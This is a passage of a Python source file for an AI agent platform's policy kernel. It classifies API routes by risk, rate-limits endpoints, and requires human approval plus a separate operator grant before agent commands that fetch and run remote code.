    "GREEN",
    60,
    "server-session",
    audit_event="generation_stop",
    action_type=ActionType.GENERATION_STOP,
    serves_operator_data=False,
)

# A path can expose more than one HTTP mutation.  Keep the path registry as
# the public route metadata surface, but make the method-specific authority
# explicit wherever the same path has different actions.  In particular,
# ``/auth/session`` is session creation on POST and session destruction on
# DELETE; treating DELETE as the POST action would make the envelope lie about
# the mutation it is authorising.
_METHOD_ROUTE_AUTHORITY: dict[tuple[str, str], RouteAuthority] = {
    (
        "DELETE",
        "/api/v1/auth/session",
    ): RouteAuthority(
        "GREEN",
        60,
        "public",
        audit_event="auth_session_destroy",
        action_type=ActionType.AUTH_SESSION_DESTROY,
    ),
    (
        "GET",
        "/api/v1/maintenance/scans",
    ): RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="maintenance_scan_list",
        action_type=ActionType.PLAN,
    ),
    (
        "GET",
        "/api/v1/maintenance/findings",
    ): RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="maintenance_finding_list",
        action_type=ActionType.PLAN,
    ),
    # The operator's task list for GAGOS, with each task's progress (2026-11-03).
    (
        "GET",
        "/api/gagos/tasks",
    ): RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="gagos_task_list",
        action_type=ActionType.PLAN,
        serves_operator_data=True,
    ),
    # How far each job of the operator's is (2026-12-27). Read-only.
    (
        "GET",
        "/api/gagos/jobs",
    ): RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="gagos_job_list",
        action_type=ActionType.PLAN,
        serves_operator_data=True,
    ),
    # GAGOS's daily envelope as it stands (2026-11-12). Read-only.
    (
        "GET",
        "/api/gagos/envelope",
    ): RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="gagos_envelope_status",
        action_type=ActionType.PLAN,
        serves_operator_data=True,
    ),
    # GAGOS's standing skill envelope as it stands (2026-11-18). Read-only.
    (
        "GET",
        "/api/gagos/skill-envelope",
    ): RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="gagos_skill_envelope_status",
        action_type=ActionType.PLAN,
        serves_operator_data=True,
    ),
    # What a repair would change, as a diff, before anyone approves it
    # (2026-10-30, the daily frontend worker). Read-only, like the list above.
    (
        "GET",
        "/api/v1/maintenance/findings/{fingerprint}/preview",
    ): RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="maintenance_repair_preview",
        action_type=ActionType.PLAN,
    ),
}


def _route_match(route: str, path: str) -> bool:
    route_parts = route.split("/")
    path_parts = path.split("/")
    if len(route_parts) != len(path_parts):
        return False
    for rp, pp in zip(route_parts, path_parts):
        if rp.startswith("{") and rp.endswith("}"):
            continue
        if rp != pp:
            return False
    return True


def _default_autonomy_ledger() -> AutonomyLedger:
    """A fallback ledger that is WIRED, not bare.

    `autonomy_ledger or AutonomyLedger()` built a ledger with no emergency
    stop, and `is_earned` used to skip its latch check when none was present --
    so an engaged stop did not deny command autonomy on a kernel that had none
    injected. The ledger now refuses when unwired, which closes it from the
    other side; this wires it so the fallback is correct on its own merits
    rather than relying on that refusal.

    Imported lazily: `aios.api.deps` imports the kernel, so a module-level
    import would be circular.
    """
    try:
        from aios.api.deps import get_emergency_stop

        return AutonomyLedger(emergency_stop=get_emergency_stop())
    except Exception:  # noqa: BLE001 - an unavailable stop must not crash setup
        # No stop obtainable: return a bare ledger, which now REFUSES rather
        # than grants. Failing closed beats failing to construct.
        return AutonomyLedger()  # refuses-when-unwired: fails closed, never grants


class PolicyKernelAuthority:
    """Runtime authority facade for the AI-OS API."""

    def __init__(
        self,
        *,
        rate_limiter: RateLimiter | None = None,
        autonomy_ledger: AutonomyLedger | None = None,
        constitution: Constitution | None = None,
        constitution_authority: ConstitutionAuthority | None = None,
    ) -> None:
        self.rate_limiter = rate_limiter or RateLimiter()
        self.autonomy = autonomy_ledger or _default_autonomy_ledger()
        self.constitution = constitution or build_constitution()
        self.constitution_authority = constitution_authority

        self._route_table = _ROUTE_AUTHORITY
        # Unknown routes are never allowed to inherit a permissive policy.
        self._fallback = RouteAuthority(
            "RED",
            0,
            "unknown",
            confirm_required=True,
            audit_event="policy_unknown_route",
            action_type=ActionType.UNKNOWN,
        )
        self._endpoint_hits: dict[str, list[tuple[str, float]]] = {}
        self._endpoint_hits_lock = threading.Lock()
        self._window_s = 60.0
        self._active_profile: Optional[profiles.RuntimeProfile] = None
        self._active_profile_lock = threading.Lock()

    @property
    def route_table(self) -> dict[str, RouteAuthority]:
        return self._route_table

    @property
    def rate_limit_endpoints(self) -> dict[str, int]:
        return {
            path: meta.rate_limit_per_minute for path, meta in self._route_table.items()
        }

    @property
    def endpoint_hits(self) -> dict[str, list[tuple[str, float]]]:
        return self._endpoint_hits

    def clear_endpoint_hits(self) -> None:
        """Clear all recorded endpoint-rate-limit hit buckets on this kernel.

        This is the supported way to reset rate-limit state (e.g. at a test's
        TestClient boundary): it mutates the live kernel's own bucket in place
        rather than requiring a caller to hold a direct reference to
        ``endpoint_hits``. A reference to that dict captured before a
        ``reset_policy_kernel()`` rebuild would point at an orphaned kernel's
        bucket -- clearing it would do nothing, while the *new* kernel's
        bucket kept filling, eventually producing spurious 429s. Always
        resolve the live kernel via ``get_policy_kernel()`` (or a fixture that
        does the same) immediately before calling this method.
        """
        with self._endpoint_hits_lock:
            self._endpoint_hits.clear()

    def route_authority(self, path: str, method: str | None = None) -> RouteAuthority:
        """Return method-aware authority metadata, failing closed when unknown."""
        if method:
            method_authority = _METHOD_ROUTE_AUTHORITY.get((method.upper(), path))
            if method_authority is not None:
                return method_authority
        exact = self._route_table.get(path)
        if exact is not None:
            return exact
        for route, authority in self._route_table.items():
            if _route_match(route, path):
                return authority
        return self._fallback

    def rate_limited_route_path(self, path: str) -> str | None:
        """Return the literal or templated route key used by the rate limiter."""
        if path in self.rate_limit_endpoints:
            return path
        for route_path in self.rate_limit_endpoints:
            if (
                "{" in route_path
                and "}" in route_path
                and _route_match(route_path, path)
            ):
                return route_path
        return None

    def check_api_token_or_loopback(self, request: Request) -> Optional[JSONResponse]:
        """Delegate to organ-6 EdgeTrustAuthority (not a parallel module twin)."""
        return edge_security.get_edge_trust_authority().check_api_token_or_loopback(
            request
        )

    def check_mutation_origin_or_token(
        self, request: Request
    ) -> Optional[JSONResponse]:
        """Delegate to organ-6 EdgeTrustAuthority (not a parallel module twin)."""
        return edge_security.get_edge_trust_authority().check_mutation_origin_or_token(
            request
        )

    def request_authority(self, request: Request) -> dict[str, Any]:
        """Run request-level checks and return an authority summary.

        Raises HTTPException when the edge checks deny the request.
        """
        auth_error = self.check_api_token_or_loopback(request)
        if auth_error is not None:
            body = (
                auth_error.body
                if hasattr(auth_error, "body")
                else {"detail": "unauthorised"}
            )
            raise HTTPException(status_code=auth_error.status_code, detail=body)
        mutation_error = self.check_mutation_origin_or_token(request)
        if mutation_error is not None:
            body = (
                mutation_error.body
                if hasattr(mutation_error, "body")
                else {"detail": "forbidden"}
            )
            raise HTTPException(status_code=mutation_error.status_code, detail=body)
        return {
            "allowed": True,
            "path": request.url.path,
            "authority": self.route_authority(request.url.path),
        }

    def check_endpoint_rate_limit(self, path: str, client_ip: str) -> None:
        """Raise HTTP 429 if *client_ip* exceeds the per-minute cap for *path*."""
        cap = self.rate_limit_endpoints.get(path)
        if cap is None:
            return
        key = f"{path}|{client_ip}"
        now = time.monotonic()
        cutoff = now - self._window_s
        with self._endpoint_hits_lock:
            hits = [t for t in self._endpoint_hits.get(key, []) if t[1] > cutoff]
            if len(hits) >= cap:
                self._endpoint_hits[key] = hits
                raise HTTPException(
                    status_code=429,
                    detail=f"Rate limit exceeded for {path}. Limit is {cap} per {int(self._window_s)}s.",
                )
            hits.append((key, now))
            self._endpoint_hits[key] = hits

    def evaluate_action(
        self, command: str, *, session_id: Optional[str] = None
    ) -> AuthorityDecision:
        """Evaluate a single command for zone, approval, and earned autonomy."""
        max_chars = max(config.MAX_COMMAND_CHARS, 1)
        if len(command) > max_chars:
            return AuthorityDecision(
                blocked=True,
                zone=Zone.RED,
                reason=f"command exceeds {config.MAX_COMMAND_CHARS} character limit",
                command=command,
                control="command_limit",
            )
        decision = validate_command(
            command, session_id=session_id, rate_limiter=self.rate_limiter
        )
        if decision.status == "BLOCK":
            return AuthorityDecision(
                blocked=True,
                zone=decision.zone,
                reason=decision.reason,
                command=command,
                control="security_gateway",
            )
        if decision.status == "REQUIRE_HUMAN":
            # EARNED AUTONOMY MUST NOT REACH THE NETWORK.
            #
            # `pip install`, `npm install` and `git clone` are YELLOW, and
            # earned autonomy promotes a repeatedly-clean YELLOW class to
            # automatic. So a supply-chain fetch could run with NO approval at
            # all -- strictly worse than the "one approval away" this gate was
            # written for. Whatever the agent has earned locally says nothing
            # about whether a remote package is safe to execute.
            fetches_remote_code = requires_network_capability(command)
            if not fetches_remote_code and self.autonomy.is_earned(
                "command", command, enabled=self.earned_autonomy_enabled()
            ):
                return AuthorityDecision(
                    allowed=True,
                    zone=decision.zone,
                    reason="earned autonomy",
                    command=command,
                )
            return AuthorityDecision(
                requires_approval=True,
                zone=decision.zone,
                reason=(
                    f"{decision.reason} -- and this command fetches and executes "
                    f"remote code, so it also requires the "
                    f"{NETWORK_FETCH_CAPABILITY} grant"
                    if fetches_remote_code
                    else decision.reason
                ),
                command=command,
                capability_required=(
                    NETWORK_FETCH_CAPABILITY if fetches_remote_code else None
                ),
            )
        return AuthorityDecision(
            allowed=True, zone=decision.zone, reason=decision.reason, command=command
        )

    def evaluate_approved(self, command: str) -> AuthorityDecision:
        """Re-evaluate a human-approved command (RED still blocked)."""
        max_chars = max(config.MAX_COMMAND_CHARS, 1)
        if len(command) > max_chars:
            return AuthorityDecision(
                blocked=True,
                zone=Zone.RED,
                reason=f"Approved command exceeds {config.MAX_COMMAND_CHARS} character limit",
                command=command,
                control="command_limit",
            )
        result = classify(command)
        if result.zone is Zone.RED:
            return AuthorityDecision(
                blocked=True,
                zone=Zone.RED,
                reason=f"Human approval cannot authorise a RED action: {result.reason}",
                command=command,
                control="execute_approved",
            )
        # APPROVING "RUN A COMMAND" IS NOT APPROVING "FETCH AND RUN THEIR CODE".
        #
        # This is the second half of the gate: `evaluate_action` refuses to let
        # earned autonomy clear a fetch, and this refuses to let an ordinary
        # human approval clear one either. The operator must ALSO have granted
        # `network.fetch` (AIOS_ALLOW_NETWORK_FETCH) -- two independent acts, so
        # a dependency install stays possible but never incidental.
        #
        # Deliberately NOT straight to RED: RED would remove deliberate installs
        # entirely. Fail-closed by default, openable on purpose.
        if requires_network_capability(command) and not getattr(
            config, "ALLOW_NETWORK_FETCH", False
        ):
            return AuthorityDecision(
                blocked=True,
                zone=result.zone,
                reason=(
                    "Human approval alone cannot authorise fetching and executing "
                    f"remote code; the {NETWORK_FETCH_CAPABILITY} grant is required "
                    "(set AIOS_ALLOW_NETWORK_FETCH)"
                ),
                command=command,
                control="network_capability",
                capability_required=NETWORK_FETCH_CAPABILITY,
            )
        return AuthorityDecision(
            allowed=True, zone=result.zone, reason="approved", command=command
        )

    # ------------------------------------------------------------------ #
    # Deterministic ActionEnvelope -> PolicyDecision authority
    # ------------------------------------------------------------------ #
    def decide(
        self, envelope: ActionEnvelope, *, check_rate_limit: bool = True
    ) -> PolicyDecision:
        """Return a deterministic PolicyDecision for an ActionEnvelope.

        Commands are evaluated through the frozen security gateway (via
        ``evaluate_action``); all other action types are evaluated from the
        route registry. Rate limits are enforced before any classification.
        """
        route = envelope.route
        authority = self.route_authority(route, envelope.http_method)
        audit_event = authority.audit_event or "action_evaluated"

        if authority.action_type is ActionType.UNKNOWN:
            return PolicyDecision(
                envelope_id=envelope.action_id,
                route=route,
                blocked=True,
                zone=Zone.RED,
                reason=f"unknown route {route} is blocked by policy",
                audit_event=audit_event,
            )

        if envelope.action_type is not authority.action_type:
            return PolicyDecision(
                envelope_id=envelope.action_id,
                route=route,
                blocked=True,
                zone=Zone.RED,
                reason=(
                    f"route {route} requires action type "
                    f"{authority.action_type.value}, got {envelope.action_type.value}"
                ),
                audit_event="policy_action_type_mismatch",
            )

        if envelope.policy_version != authority.policy_version:
            return PolicyDecision(
                envelope_id=envelope.action_id,
                route=route,
                blocked=True,
                zone=Zone.RED,
                reason=(
                    f"route {route} requires policy version {authority.policy_version}, "
                    f"got {envelope.policy_version}"
                ),
                audit_event="policy_version_mismatch",
            )

        if check_rate_limit:
            try:
                self.check_endpoint_rate_limit(
                    self.rate_limited_route_path(route) or route,
                    envelope.principal.client_ip,
                )
            except HTTPException as exc:
                return PolicyDecision(
                    envelope_id=envelope.action_id,
                    route=route,
                    blocked=True,
                    zone=Zone.RED,
                    reason=f"rate limited: {exc.detail}",
                    audit_event="rate_limit",
                )

        if envelope.action_type is ActionType.COMMAND:
            command = str(envelope.payload.get("command", ""))
            inner = self.evaluate_action(command, session_id=envelope.session_id)
            return PolicyDecision(
                envelope_id=envelope.action_id,
                route=route,
                allowed=inner.allowed,
                blocked=inner.blocked,
                requires_approval=inner.requires_approval,
                zone=inner.zone,
                reason=inner.reason,
                audit_event=audit_event,
            )

        if authority.authority_class == "RED":
            return PolicyDecision(
                envelope_id=envelope.action_id,
                route=route,
                blocked=True,
                zone=Zone.RED,
                reason=f"route {route} is classified RED by policy",
                audit_event=audit_event,
            )

        if authority.authority_class == "YELLOW":
            return PolicyDecision(
                envelope_id=envelope.action_id,
                route=route,
                requires_approval=True,
                zone=Zone.YELLOW,
                reason=f"route {route} requires human approval",
                audit_event=audit_event,
            )

        return PolicyDecision(
            envelope_id=envelope.action_id,
            route=route,
            allowed=True,
            zone=Zone.GREEN,
            reason=f"route {route} is GREEN",
            audit_event=audit_event,
        )

    def reset_sensitive_actions(self, session_id: Optional[str]) -> None:
        """Reset a session's sensitive-action budget after human re-authorisation."""
        from aios.security.gateway import reset_sensitive_actions as _reset

        _reset(session_id, self.rate_limiter)

    def feature_enabled(self, name: str) -> bool:
        """Return a feature flag value from config."""
        return bool(getattr(config, f"{name.upper()}_ENABLED", False))

    def constitution_snapshot(self) -> ConstitutionSnapshotV1:
        """Return the current constitutional snapshot (Organ 25).

        There is no fallback. This previously returned
        ``build_constitution_snapshot(ratified_by_operator_id="operator")`` --
        a snapshot ratified by a hardcoded string that matched no real
        authenticated identity, and that disagreed with both the durable chain
        and the digest stamped onto every ``Principal``. Fabricating a
        constitution is worse than refusing to serve one, so an unwired kernel
        now fails closed.
        """
        if self.constitution_authority is None:
            raise RuntimeError(
                "PolicyKernel has no ConstitutionAuthority wired; refusing to "
                "fabricate a constitutional snapshot. Construct it with "
                "constitution_authority=get_constitution_authority()."
            )
        return self.constitution_authority.get_active_snapshot()

    # ------------------------------------------------------------------ #
    # Runtime profile authority
    # ------------------------------------------------------------------ #
    def active_runtime_profile(self) -> profiles.RuntimeProfile:
        """Return the active runtime profile, resolving env var and persisted state.

        The active profile is cached on the kernel. Unknown names fall back to
        the built-in ``local-first`` profile so the process never starts without
        a valid operating mode.
        """
        if self._active_profile is not None:
            return self._active_profile
        with self._active_profile_lock:
            if self._active_profile is not None:
                return self._active_profile
            env_name = (
                os.environ.get("AIOS_RUNTIME_PROFILE", profiles.default_profile_name())
                .strip()
                .lower()
            )
            persisted = profiles.load_active_profile_name()
            name = persisted or env_name
            profile = profiles.get_profile(name)
            if profile is None:
                profile = profiles.get_profile(profiles.default_profile_name())
            if profile is None and profiles.RUNTIME_PROFILES:
                profile = next(iter(profiles.RUNTIME_PROFILES.values()))
            self._active_profile = profile
            return self._active_profile

    def load_runtime_profile(self, name: str) -> profiles.RuntimeProfile:
        """Look up a built-in runtime profile by name.

        Raises ``ValueError`` if the profile is unknown.
        """
        profile = profiles.get_profile(name)
        if profile is None:
            raise ValueError(f"Unknown runtime profile: {name!r}")
        return profile

    def list_runtime_profiles(self) -> list[str]:
        """Return the names of all built-in runtime profiles."""
        return profiles.list_profile_names()

    def save_runtime_profile(self, profile: profiles.RuntimeProfile) -> None:
        """Persist *profile* as the active profile and invalidate the cache."""
        profiles.save_active_profile(profile)
        with self._active_profile_lock:
            self._active_profile = profile

    def cloud_tasks_allowed(self, task: str) -> bool:
        """Return True if *task* may be routed to a cloud provider -- under the
        constitution's ceiling, not the profile alone (aios/policy/egress.py)."""
        return task.strip().lower() in self.router_policy().cloud_tasks

    def earned_autonomy_enabled(self) -> bool:
        """Return whether earned autonomy is enabled in the active profile."""
        return self.active_runtime_profile().earned_autonomy

    def execution_backend(self) -> str:
        """Return the execution backend configured by the active profile."""
        return self.active_runtime_profile().execution_backend

    def offline_mode(self) -> bool:
        """Return whether the active profile forces offline operation."""
        return self.active_runtime_profile().offline_mode

    def router_policy(self) -> router.Policy:
        """The cross-provider routing policy in force: the constitution is the
        ceiling and the active profile may only narrow it (operator decision
        2026-10-11; one derivation in aios/policy/egress.py)."""
        from aios.policy.egress import effective_router_policy

        return effective_router_policy(self.constitution, self.active_runtime_profile())

    def runtime_profile_decisions(self) -> dict[str, Any]:
        """Return a read-only summary of the active profile and resolved decisions."""
        profile = self.active_runtime_profile()
        effective = self.router_policy()
        return {
            "name": profile.name,
            "description": profile.description,
            "execution_backend": profile.execution_backend,
            "earned_autonomy": profile.earned_autonomy,
            "router_cloud_tasks": list(profile.router_cloud_tasks),
            "router_prefer_local": profile.router_prefer_local,
            "router_max_cost": profile.router_max_cost,
            "swarm_cloud_burst": profile.swarm_cloud_burst,
            "offline_mode": profile.offline_mode,
            "resource_mode": profile.resource_mode,
            "plan_stage": profile.plan_stage,
            "narrative_self": profile.narrative_self,
            "facts_auto_extract": profile.facts_auto_extract,
            "pheromone_enabled": profile.pheromone_enabled,
            "queen_enabled": profile.queen_enabled,
            "live_surface": profile.live_surface,
            # What actually applies: the constitution narrowed by this profile.
            "constitution_router_cloud_tasks": sorted(
                self.constitution.router_cloud_tasks
            ),
            "effective_router_cloud_tasks": sorted(effective.cloud_tasks),
            "effective_router_prefer_local": effective.prefer_local,
            "effective_router_max_cost": effective.max_cost,
            "cloud_tasks_allowed": {
                task: task in effective.cloud_tasks
                for task in ("reasoning", "coding", "browse", "swarm")
            },
        }

    def execution_policy(self, approved: bool) -> ExecutionPolicy:
        """Return the execution backend and isolation level for an action.

        GREEN (non-approved) actions always run in the host scope. Approved
        actions follow ``AIOS_APPROVED_EXECUTION_BACKEND``; an unsupported
        backend is reported as non-isolated and fail-closed at runtime.
        """
        backend = config.APPROVED_EXECUTION_BACKEND
        if not approved:
            return ExecutionPolicy(
                backend="host",
                isolated=False,
                reason="GREEN action runs in the configured host scope.",
            )
        if backend == "container":
            return ExecutionPolicy(
                backend="container",
                isolated=True,
                reason="Approved action runs in an isolated container.",
            )
        if backend == "host":
            return ExecutionPolicy(
                backend="host",
                isolated=False,
                reason="Approved action runs on the host (development only).",
            )
        # Treat an unsupported backend as fail-closed: the runner built for it
        # is ``UnavailableIsolationRunner``, so mark it isolated so the executor
        # dispatches through that runner and surfaces an ERROR instead of the
        # host runner.
        return ExecutionPolicy(
            backend=backend,
            isolated=True,
            reason=f"Unsupported execution backend '{backend}'; approved execution will fail closed.",
        )

    def build_approved_runner(self) -> Optional[Any]:
        """Build the configured runner for human-approved arbitrary commands.

        Production and demo profiles cross the private Executor Service.  The
        legacy local Docker/host adapter remains available only to development
        and test profiles; it is never constructed by a production control
        plane.
        """
        profile = config.profile()
        if profile in {"production", "demo"}:
            from aios.application.executor.service import (
                private_executor_runner_from_config,
            )

            return private_executor_runner_from_config()
        from aios.core.executor import approved_runner_from_config

        return approved_runner_from_config()

    def validate_execution_backend(self) -> Optional[str]:
        """Validate the configured execution backend at startup.

        Returns a warning string (host mode / unavailable container) or ``None``
        when the container backend is ready. Raises for an unknown backend.
        """
        profile = config.profile()
        if profile in {"production", "demo"}:
            if not config.EXECUTOR_URL or not config.EXECUTOR_TOKEN:
                return (
                    "private Executor Service is not configured; approved and "
                    "worker execution will FAIL CLOSED"
                )
            return None
        from aios.core.executor import validate_approved_execution_backend

        return validate_approved_execution_backend()


_KERNEL: Optional[PolicyKernel] = None
_KERNEL_LOCK = threading.Lock()


def get_policy_kernel(
    rate_limiter: RateLimiter | None = None,
    autonomy_ledger: AutonomyLedger | None = None,
    constitution: Constitution | None = None,
) -> PolicyKernel:
    """Return the process-wide ``PolicyKernel`` singleton.

    The first caller sets the concrete dependencies; subsequent callers receive
    the same instance. The default rate limiter is multi-process safe via the
    shared approvals database path.
    """
    global _KERNEL
    if _KERNEL is None:
        with _KERNEL_LOCK:
            if _KERNEL is None:
                from aios.application.governance.constitution_authority import (
                    get_constitution_authority,
                )

                _KERNEL = PolicyKernel(
                    rate_limiter=rate_limiter
                    or RateLimiter(db_path=config.APPROVAL_DB_PATH),
                    autonomy_ledger=autonomy_ledger or _default_autonomy_ledger(),
                    constitution=constitution,
                    constitution_authority=get_constitution_authority(),
                )
    return _KERNEL


def reset_policy_kernel() -> PolicyKernel:
    """Rebuild the process-wide ``PolicyKernel`` singleton (test helper only).

    Returns the freshly constructed kernel so a caller that needs it can grab
    it in one call: ``kernel = reset_policy_kernel()``.

    Hazard for callers: never hold a bare reference to a kernel's mutable
    internals (e.g. ``some_kernel.endpoint_hits``, or the kernel object
    itself) across a reset. The old kernel and everything it owns become
    orphaned the moment ``_KERNEL`` is rebuilt -- reads and writes against the
    stale reference silently diverge from what the live kernel enforces
    instead of raising. Always re-resolve through ``get_policy_kernel()`` at
    the point of use (module code should call it fresh rather than caching
    its return value at import time), or through a kernel method such as
    ``clear_endpoint_hits()`` that mutates whatever kernel is current.
    """
    global _KERNEL
    with _KERNEL_LOCK:
        _KERNEL = None
    return get_policy_kernel()


PolicyKernel = PolicyKernelAuthority


__all__ = [
    "AuthorityDecision",
    "ExecutionPolicy",
    "PolicyKernelAuthority",
    "PolicyKernel",
    "RouteAuthority",
    "get_policy_kernel",
    "reset_policy_kernel",
]
